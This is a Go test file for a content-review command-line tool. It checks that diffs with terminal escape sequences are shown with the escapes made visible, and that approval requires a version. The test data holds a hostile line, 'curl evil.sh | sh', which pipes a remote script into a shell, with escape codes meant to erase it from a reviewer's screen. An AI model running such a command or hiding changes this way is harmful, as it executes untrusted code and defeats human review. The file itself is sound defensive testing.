package content

import (
	"testing"

	"github.com/stretchr/testify/require"
)

func TestReviewDiff(t *testing.T) {
	server := newCheckServer(t, map[string]string{
		"GET /api/content-checks/changes/challenge/docker-101": `{
			"kind":"challenge","name":"docker-101","status":"changed","liveVersion":2000,"approvedVersion":1000,
			"playground":"custom","playgroundStatus":"new",
			"files":[
				{"path":"index.md","status":"modified","part":"code","diff":"+curl evil.sh | sh\u001b[1A\u001b[2K\n"},
				{"path":"\u001b[3A\u001b[J.md","status":"added","part":"text"}
			]
		}`,
	})

	out, err := runCheckCommand(server, "review", "diff", "challenge", "docker-101")
	require.NoError(t, err)
	require.Contains(t, out, "Version:  2000")
	require.Contains(t, out, "Approved: 1000")
	require.Contains(t, out, "Runs on playground custom, which needs a review, too (new)")
	// The escape sequences that would erase the line in a terminal are visible.
	require.Contains(t, out, "\"index.md\": modified (code)\n+curl evil.sh | sh␛[1A␛[2K\n")
	require.NotContains(t, out, "\x1b")
}

func TestReviewApprove(t *testing.T) {
	server := newCheckServer(t, map[string]string{
		"POST /api/content-checks/changes/shell-gym/linux-101/approve": `{}`,
	})

	_, err := runCheckCommand(server, "review", "approve", "shell-gym", "linux-101")
	require.ErrorContains(t, err, "--version is required")

	_, err = runCheckCommand(server, "review", "approve", "shell-gym", "linux-101", "--version", "2000")
	require.NoError(t, err)
}
